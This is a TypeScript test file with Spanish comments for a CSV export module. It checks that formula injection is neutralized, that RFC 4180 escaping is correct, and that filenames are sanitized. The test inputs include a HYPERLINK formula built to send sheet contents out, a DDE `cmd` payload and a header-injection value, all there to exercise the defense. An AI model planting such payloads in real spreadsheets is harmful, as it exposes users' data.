import { numero, paraNombreDeArchivo, texto } from "./csv.ts";

/**
 * Pruebas de cómo se escribe un CSV — code review del task 008.
 *
 *   npm run pruebas:csv
 *
 * ---------------------------------------------------------------------------
 * Qué se está protegiendo
 * ---------------------------------------------------------------------------
 * `texto()` **es una defensa de seguridad**, no un formateador: neutraliza la
 * inyección de fórmulas de Excel sobre datos que vienen del Excel del cliente.
 * Estuvo copiada en tres rutas, sin exportar y por tanto sin una sola aserción,
 * hasta que el code review lo levantó.
 *
 * El ataque, para que nadie lo "simplifique" después: una celda que empiece con
 * `=`, `+`, `-` o `@` la interpretan Excel, LibreOffice y Sheets como fórmula.
 * `=HYPERLINK("http://…"&A1,"clic")` manda el contenido de la hoja a un tercero
 * en cuanto alguien abre el archivo y acepta el aviso.
 *
 * Sin base y sin navegador.
 */

let fallas = 0;

function igual(descripcion: string, esperado: unknown, obtenido: unknown): void {
  if (JSON.stringify(esperado) === JSON.stringify(obtenido)) {
    console.log(`  ✓ ${descripcion}`);
    return;
  }
  fallas += 1;
  console.log(
    `  ✗ ${descripcion}\n      esperado ${JSON.stringify(esperado)}\n      obtenido ${JSON.stringify(obtenido)}`,
  );
}

console.log("\nEscritura de CSV\n");

// ---------------------------------------------------------------------------
console.log("  Neutralización de fórmulas");
// ---------------------------------------------------------------------------

igual("un `=` al principio", "'=SUMA(A1)", texto("=SUMA(A1)"));
igual("un `+`", "'+1", texto("+1"));
igual("un `-`", "'-1", texto("-1"));
igual("una `@`", "'@import", texto("@import"));
igual(
  "el ataque completo con HYPERLINK, que exfiltra la hoja al abrirse",
  `"'=HYPERLINK(""http://x""&A1,""clic"")"`,
  texto('=HYPERLINK("http://x"&A1,"clic")'),
);
igual(
  "🚨 con espacio antes: Excel lo recorta ANTES de decidir si es fórmula, y la " +
    "versión anterior solo miraba el primer carácter literal",
  "' =cmd|'/c calc'!A1",
  texto(" =cmd|'/c calc'!A1"),
);
igual("con varios espacios antes", "'   =SUMA(A1)", texto("   =SUMA(A1)"));
igual("tabulador al principio", "'\tfoo", texto("\tfoo"));
igual("retorno de carro al principio", `"'\rfoo"`, texto("\rfoo"));

igual(
  "un texto normal NO se toca: neutralizar de más ensucia el dato",
  "Publicidad",
  texto("Publicidad"),
);
igual(
  "un `=` en medio tampoco: solo el principio decide fórmula",
  "cuenta=2",
  texto("cuenta=2"),
);
igual(
  "un guion en medio, que es medio catálogo del cliente",
  "Obra - fase 2",
  texto("Obra - fase 2"),
);

// ---------------------------------------------------------------------------
console.log("\n  Escape RFC 4180");
// ---------------------------------------------------------------------------

igual("una coma obliga a envolver", '"Obra, fase 2"', texto("Obra, fase 2"));
igual(
  "las comillas se duplican dentro de las comillas",
  '"Dijo ""sí"""',
  texto('Dijo "sí"'),
);
igual("un salto de línea", '"linea1\nlinea2"', texto("linea1\nlinea2"));
igual(
  "coma y comilla juntas",
  '"a,""b"""',
  texto('a,"b"'),
);
igual("sin nada que escapar, sale tal cual", "Terreno", texto("Terreno"));
igual("null es celda vacía, no la palabra null", "", texto(null));
igual("la cadena vacía", "", texto(""));

igual(
  "🚨 el orden importa: se neutraliza y LUEGO se envuelve, o la comilla simple " +
    "quedaría dentro sin proteger nada",
  `"'=a,b"`,
  texto("=a,b"),
);

// ---------------------------------------------------------------------------
console.log("\n  Números: el CSV existe para volver a sumarlos");
// ---------------------------------------------------------------------------

igual("un entero", "455", numero(455));
igual("con decimales, sin redondear", "2548271.18", numero(2548271.18));
igual("sin separador de miles ni moneda", "254076484.16", numero(254076484.16));
igual("un negativo", "-7249469", numero(-7249469));
igual("el cero es un cero", "0", numero(0));
igual(
  "🚨 null es celda vacía y NO cero: 'no hay dato' y 'vale cero' son " +
    "afirmaciones financieras distintas",
  "",
  numero(null),
);

// ---------------------------------------------------------------------------
console.log("\n  Nombres de archivo");
// ---------------------------------------------------------------------------

igual("acentos fuera", "ahuehuetes", paraNombreDeArchivo("Ahuehuetes"));
igual(
  "con acentos y espacios",
  "marketing-y-comercializacion",
  paraNombreDeArchivo("Marketing y Comercialización"),
);
igual(
  "🚨 comillas y saltos fuera: este valor va a una cabecera HTTP y una " +
    "comilla ahí es inyección de cabecera",
  "a-b",
  paraNombreDeArchivo('a"\nb'),
);
igual("sin guiones al principio ni al final", "obra", paraNombreDeArchivo("  Obra  "));
igual(
  "la ñ se vuelve n, que es lo que hace `quitarAcentos` — se fija aquí para " +
    "que cambiarlo sea una decisión y no un descuido",
  "constructora-pena",
  paraNombreDeArchivo("Constructora Peña"),
);

console.log(
  fallas === 0
    ? "\n  Todas las pruebas de CSV pasan.\n"
    : `\n  ${fallas} falla(s).\n`,
);

if (fallas > 0) process.exitCode = 1;
